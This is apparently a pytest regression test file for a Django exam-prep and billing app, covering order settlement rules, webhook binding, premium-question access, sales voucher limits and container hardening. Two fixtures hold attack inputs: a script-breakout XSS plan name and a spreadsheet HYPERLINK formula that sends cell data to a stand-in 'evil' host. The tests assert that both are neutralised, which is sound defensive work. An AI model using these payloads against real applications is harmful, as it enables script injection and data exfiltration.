"""Regression tests for the medium-high review batch (2026-12-15).

- Manual order reject/verify only act on unsettled orders.
- Webhooks are bound to the order's own gateway + mode.
- Access-code admin page embeds plan data via json_script (no </script> breakout).
- Admin exam-results CSV neutralises spreadsheet formulas.
- Premium quiz questions are not listable without an attempt.
- Sales staff cannot discount entitlements.
- Container hardening: .dockerignore, non-root runtime.
"""
from decimal import Decimal
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import pytest
from django.contrib.auth import get_user_model
from django.core.exceptions import ValidationError
from django.test import Client
from django.utils import timezone
from rest_framework.test import APIClient

from apps.billing import services
from apps.billing.models import ExamOrder, ExamPlan, PaymentWebhookEvent
from apps.billing.gateways import base as gw_base
from apps.exambank.models import ExamSession, ExamVisitor
from apps.exambank.services import access_codes
from apps.quizzes.models import Question, Quiz

User = get_user_model()
ROOT = Path(__file__).resolve().parent.parent


@pytest.fixture
def superadmin(db):
    return User.objects.create_user(email='root@passmark.test', password='pw-12345-secure', role='superadmin',
                                    is_staff=True, is_superuser=True)


@pytest.fixture
def plan(db):
    return ExamPlan.objects.create(code='pack-5', name='Five pack', plan_kind=ExamPlan.KIND_PACK,
                                   billing_interval=ExamPlan.INTERVAL_ONE_TIME, valid_days=60,
                                   attempts_count=5, price=Decimal('50.00'), currency='SLE',
                                   exam_types=['WASSCE'])


def _order(plan, user, **kw):
    base = dict(user=user, plan=plan, amount=plan.price, currency=plan.currency,
                gateway='orange_money', gateway_mode='live')
    base.update(kw)
    return ExamOrder.objects.create(**base)


# ── Manual order reject / verify ───────────────────────────────────────────

def test_reject_refuses_paid_and_refunded_orders(superadmin, plan):
    buyer = User.objects.create_user(email='buyer@passmark.test', password='pw-12345-secure', role='student')
    paid = _order(plan, buyer)
    services.fulfill_paid_order(paid, transaction_id='TX-1')
    paid.refresh_from_db()
    assert paid.status == ExamOrder.STATUS_PAID

    with pytest.raises(ValidationError):
        services.reject_manual_order(paid, actor=superadmin, reason='fraud suspected')
    paid.refresh_from_db()
    assert paid.status == ExamOrder.STATUS_PAID

    refunded = _order(plan, buyer, status=ExamOrder.STATUS_REFUNDED)
    with pytest.raises(ValidationError):
        services.reject_manual_order(refunded, actor=superadmin, reason='duplicate order')
    refunded.refresh_from_db()
    assert refunded.status == ExamOrder.STATUS_REFUNDED


def test_reject_pending_order_still_works_and_api_returns_fresh_status(superadmin, plan):
    buyer = User.objects.create_user(email='buyer2@passmark.test', password='pw-12345-secure', role='student')
    order = _order(plan, buyer, status=ExamOrder.STATUS_AWAITING_VERIFICATION)
    api = APIClient()
    api.force_authenticate(superadmin)
    r = api.post(f'/api/v1/billing/admin/orders/{order.pk}/reject/', {'reason': 'slip unreadable'}, format='json')
    assert r.status_code == 200, r.content
    assert r.data['status'] == ExamOrder.STATUS_FAILED
    # Rejecting it again is refused (no longer unsettled).
    again = api.post(f'/api/v1/billing/admin/orders/{order.pk}/reject/', {'reason': 'slip unreadable'}, format='json')
    assert again.status_code == 400
    order.refresh_from_db()
    assert order.status == ExamOrder.STATUS_FAILED


def test_verify_refuses_a_rejected_order(superadmin, plan):
    buyer = User.objects.create_user(email='buyer3@passmark.test', password='pw-12345-secure', role='student')
    order = _order(plan, buyer, status=ExamOrder.STATUS_AWAITING_VERIFICATION)
    stale = ExamOrder.objects.get(pk=order.pk)  # caller holds a stale copy
    services.reject_manual_order(order, actor=superadmin, reason='slip unreadable')
    with pytest.raises(ValidationError):
        services.verify_manual_order(stale, actor=superadmin)
    order.refresh_from_db()
    assert order.status == ExamOrder.STATUS_FAILED
    assert order.grant_id is None


# ── Webhook gateway/mode binding ───────────────────────────────────────────

def _fake_gateway(order):
    ev = SimpleNamespace(event_id='evt-x-1', event_type='payment.succeeded', checkout_id='',
                         reference=order.reference, transaction_ids=(), refetch=False,
                         payment=SimpleNamespace(state=gw_base.PAID, amount=order.amount,
                                                 currency=order.currency, transaction_id='TX-9',
                                                 subscription_id=''))
    return SimpleNamespace(verify_webhook=lambda *a, **k: {}, parse_event=lambda parsed: ev)


@pytest.mark.parametrize('provider,mode', [('paystack', 'live'), ('monime', 'sandbox')])
def test_webhook_for_other_gateway_or_mode_cannot_settle_order(plan, provider, mode):
    buyer = User.objects.create_user(email=f'wh-{provider}-{mode}@passmark.test', password='pw-12345-secure',
                                     role='student')
    order = _order(plan, buyer, gateway='monime', gateway_mode='live')
    with patch('apps.billing.services.registry.get', return_value=_fake_gateway(order)), \
         patch('apps.billing.services.gateway_config.credentials', return_value={}):
        out = services.process_webhook(provider, mode, b'{}', {})
    assert out['outcome'] == 'gateway_mismatch'
    order.refresh_from_db()
    assert order.status == ExamOrder.STATUS_PENDING
    assert order.grant_id is None
    assert PaymentWebhookEvent.objects.filter(order=order, outcome='gateway_mismatch').exists()


# ── XSS: plan data on the access-code console ──────────────────────────────

def test_access_code_console_escapes_plan_names(superadmin):
    ExamPlan.objects.create(code='evil', name='</script><img src=x onerror=alert(1)>',
                            plan_kind=ExamPlan.KIND_PACK, billing_interval=ExamPlan.INTERVAL_ONE_TIME,
                            valid_days=30, attempts_count=1, price=Decimal('2.00'), currency='SLE',
                            exam_types=['WASSCE'], is_active=True)
    c = Client()
    c.force_login(superadmin)
    r = c.get('/admin-tools/exam-access-codes/')
    assert r.status_code == 200
    html = r.content.decode()
    assert '<img src=x onerror=alert(1)>' not in html
    assert 'id="xc-plans-data"' in html


# ── CSV formula injection ──────────────────────────────────────────────────

def test_admin_results_csv_neutralises_formulas(superadmin):
    v = ExamVisitor.objects.create(full_name='=HYPERLINK("http://evil/?"&A2,"x")', contact_kind='phone',
                                   contact_hash='hash-evil-1', contact_masked='+232 *** 99',
                                   verified_at=timezone.now())
    ExamSession.objects.create(visitor=v, mode=ExamSession.MODE_EXAM, kind=ExamSession.KIND_SET,
                               exam_type='WASSCE', subject='Maths', items=[], answers={},
                               started_at=timezone.now(), status=ExamSession.STATUS_SUBMITTED)
    c = Client()
    c.force_login(superadmin)
    r = c.get('/admin-tools/exam-results/export/?file=csv')
    assert r.status_code == 200
    assert r['Cache-Control'] == 'private, no-store'
    body = r.content.decode()
    assert '\'=HYPERLINK' in body
    assert '\n=HYPERLINK' not in body and ',=HYPERLINK' not in body


# ── Premium quiz questions ─────────────────────────────────────────────────

def test_premium_questions_not_listable_without_attempt(db):
    teacher = User.objects.create_user(email='tq@passmark.test', password='pw-12345-secure', role='teacher')
    student = User.objects.create_user(email='sq@passmark.test', password='pw-12345-secure', role='student')
    quiz = Quiz.objects.create(title='Premium', exam_type='WASSCE', subject='Physics',
                               quiz_type=Quiz.TYPE_GRADED, created_by=teacher, is_active=True,
                               is_published=True, access_tier=Quiz.TIER_PREMIUM)
    Question.objects.create(quiz=quiz, question_text='Paid content question?',
                            question_type=Question.TYPE_MULTIPLE_CHOICE,
                            options=[{'text': 'a', 'is_correct': True}], points=1, order=1)
    api = APIClient()
    api.force_authenticate(student)
    r = api.get(f'/api/v1/quizzes/{quiz.pk}/questions/')
    assert r.status_code == 200
    rows = r.data['results'] if isinstance(r.data, dict) else r.data
    assert rows == []

    t_api = APIClient()
    t_api.force_authenticate(teacher)
    r2 = t_api.get(f'/api/v1/quizzes/{quiz.pk}/questions/')
    rows2 = r2.data['results'] if isinstance(r2.data, dict) else r2.data
    assert len(rows2) == 1


# ── Sales voucher pricing ──────────────────────────────────────────────────

@pytest.fixture
def sales(db):
    return User.objects.create_user(email='pos@passmark.test', password='pw-12345-secure', role='sales',
                                    first_name='P', last_name='OS')


def test_sales_planless_card_is_capped_to_starter_pass(sales):
    row, _ = access_codes.create(sales, sale_price='2.00', sale_currency='SLE', payment_method='cash',
                                 attempts_per_redemption=1000)
    assert row.attempts_per_redemption == 1
    assert row.valid_days == 30

    with pytest.raises(access_codes.CodeError) as exc:
        access_codes.create(sales, sale_price='2.00', sale_currency='SLE', payment_method='cash', valid_days=730)
    assert exc.value.code == 'sales_limit_exceeded'

    with pytest.raises(access_codes.CodeError) as exc:
        access_codes.create(sales, code_type='unlimited_single', sale_price='2.00', sale_currency='SLE',
                            payment_method='cash')
    assert exc.value.code == 'sales_plan_required'

    with pytest.raises(access_codes.CodeError) as exc:
        access_codes.create(sales, sale_price='0.01', sale_currency='USD', payment_method='cash')
    assert exc.value.code == 'sales_plan_required'


def test_sales_plan_card_inherits_plan_and_respects_plan_price(sales, plan):
    with pytest.raises(access_codes.CodeError) as exc:
        access_codes.create(sales, plan=str(plan.pk), sale_price='2.00', sale_currency='SLE',
                            payment_method='cash')
    assert exc.value.code == 'price_below_plan'

    row, _ = access_codes.create(sales, plan=str(plan.pk), sale_price='50.00', sale_currency='SLE',
                                 payment_method='cash', attempts_per_redemption=999, valid_days=700,
                                 exam_types=['JAMB'])
    assert row.attempts_per_redemption == 5
    assert row.valid_days == 60
    assert row.exam_types == ['WASSCE']


def test_admin_can_still_issue_custom_codes(superadmin):
    row, _ = access_codes.create(superadmin, attempts_per_redemption=20, valid_days=365)
    assert row.attempts_per_redemption == 20 and row.valid_days == 365


# ── Container hardening ────────────────────────────────────────────────────

def test_dockerignore_keeps_secrets_and_data_out_of_images():
    lines = {l.strip() for l in (ROOT / '.dockerignore').read_text(encoding='utf-8').splitlines()}
    for entry in ('.env', 'db.sqlite3', 'private_media/', 'backups/', 'media/', '.git/', 'venv/'):
        assert entry in lines, entry


def test_runtime_drops_root():
    dockerfile = (ROOT / 'Dockerfile').read_text(encoding='utf-8')
    assert 'useradd --system --uid 10001' in dockerfile
    entry = (ROOT / 'entrypoint.sh').read_text(encoding='utf-8')
    assert 'exec setpriv --reuid=app --regid=app --init-groups "$0" "$@"' in entry
    compose = (ROOT / 'docker-compose.yml').read_text(encoding='utf-8')
    assert 'entrypoint: ["/bin/sh", "-c"]' not in compose
    assert 'PASSMARK_SKIP_BOOTSTRAP: "1"' in compose
